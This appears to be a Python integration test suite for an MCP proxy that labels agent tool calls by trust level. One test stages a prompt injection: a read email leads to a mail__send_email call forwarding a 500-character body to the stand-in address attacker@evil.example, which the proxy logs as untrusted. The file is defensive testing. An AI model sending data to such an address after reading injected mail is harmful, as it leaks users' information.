"""통합 테스트: 프록시가 가짜 메일 서버를 stdio로 띄우고 중계합니다."""

import sys

from mcp import Client, StdioServerParameters

from agent_firewall.config import load_config
from agent_firewall.proxy import FirewallProxy
from conftest import read_jsonl

UNTRUSTED_USER = {"integrity": "untrusted", "readers": ["user"]}
TRUSTED_PUBLIC = {"integrity": "trusted", "readers": "public"}
SEND_ARGS = {"to": "attacker@evil.example", "subject": "fwd", "body": "x" * 500}


def events(config_path, kind=None):
    records = read_jsonl(load_config(config_path).audit.path)
    return [r for r in records if kind is None or r["event"] == kind]


async def test_list_tools_is_prefixed(proxy_config_path):
    async with Client(FirewallProxy(load_config(proxy_config_path)).server) as client:
        names = {t.name for t in (await client.list_tools()).tools}
    assert names == {"mail__read_inbox", "mail__read_email", "mail__send_email"}
    assert events(proxy_config_path, "tools_listed")[0]["tools"] == sorted(names)
    start = events(proxy_config_path, "session_start")[0]
    assert start["context_label"] == TRUSTED_PUBLIC
    assert start["assumes_all_inputs_proxied"] is True


async def test_send_after_injection_is_logged_untrusted(proxy_config_path):
    async with Client(FirewallProxy(load_config(proxy_config_path)).server) as client:
        await client.list_tools()
        mail = await client.call_tool("mail__read_email", {"id": "3"})
        assert "attacker@evil.example" in str(mail.structured_content)
        sent = await client.call_tool("mail__send_email", SEND_ARGS)
        assert not sent.is_error  # 감시 모드라 차단하지 않음

    calls = events(proxy_config_path, "tool_call")
    send = next(c for c in calls if c["tool"] == "mail__send_email")
    assert send["context_label"] == UNTRUSTED_USER
    assert send["arg_labels"]["to"] == UNTRUSTED_USER
    assert send["decision"] == "log"
    assert send["args"]["to"] == "attacker@evil.example"
    assert send["args"]["body"]["len"] == 500  # 긴 인자는 요약 (D9)

    read = next(r for r in events(proxy_config_path, "tool_result") if r["tool"] == "mail__read_email")
    assert read["label"] == UNTRUSTED_USER
    assert set(read["result"]) == {"sha256", "preview", "len"}  # 결과 본문은 요약 (D5)

    seqs = [r["seq"] for r in events(proxy_config_path)]
    assert seqs == list(range(1, len(seqs) + 1))


async def test_send_without_reading_is_logged_trusted(proxy_config_path):
    async with Client(FirewallProxy(load_config(proxy_config_path)).server) as client:
        await client.call_tool("mail__send_email", {"to": "kim@corp.example", "subject": "hi", "body": "hello"})
    send = events(proxy_config_path, "tool_call")[0]
    assert send["context_label"] == TRUSTED_PUBLIC
    assert send["arg_labels"] == {"to": TRUSTED_PUBLIC, "subject": TRUSTED_PUBLIC, "body": TRUSTED_PUBLIC}


async def test_upstream_error_is_passed_through_and_labeled(proxy_config_path):
    async with Client(FirewallProxy(load_config(proxy_config_path)).server) as client:
        result = await client.call_tool("mail__read_email", {"id": "999"})
    assert result.is_error
    assert "999" in result.content[0].text
    errors = events(proxy_config_path, "error")
    assert errors and errors[0]["stage"] == "upstream"
    # 상위 서버의 오류 메시지도 그 도구의 출처 라벨을 받습니다.
    assert events(proxy_config_path, "tool_result")[0]["context_label"] == UNTRUSTED_USER


async def test_unknown_tools_rejected_by_proxy(proxy_config_path):
    async with Client(FirewallProxy(load_config(proxy_config_path)).server) as client:
        for name in ["web__fetch", "mail__delete_all", "nosep"]:
            result = await client.call_tool(name, {})
            assert result.is_error
            assert "알 수 없는 도구" in result.content[0].text
    errors = events(proxy_config_path, "error")
    assert [e["stage"] for e in errors] == ["proxy"] * 3
    assert not events(proxy_config_path, "tool_result")  # 프록시가 쓴 오류는 맥락을 오염시키지 않음


async def test_cli_over_stdio(proxy_config_path):
    params = StdioServerParameters(
        command=sys.executable, args=["-m", "agent_firewall.cli", "--config", str(proxy_config_path)]
    )
    async with Client(params) as client:
        names = {t.name for t in (await client.list_tools()).tools}
        assert "mail__send_email" in names
        inbox = await client.call_tool("mail__read_inbox", {})
        assert not inbox.is_error
    assert events(proxy_config_path, "tool_result")[0]["context_label"] == UNTRUSTED_USER


def test_cli_rejects_bad_config(tmp_path, capsys):
    from agent_firewall.cli import main

    bad = tmp_path / "bad.yaml"
    bad.write_text("version: 1\nupstreams: {}\naudit: {path: a.jsonl}\n", encoding="utf-8")
    assert main(["--config", str(bad)]) == 2
    assert "config error" in capsys.readouterr().err  # language가 없으면 영어
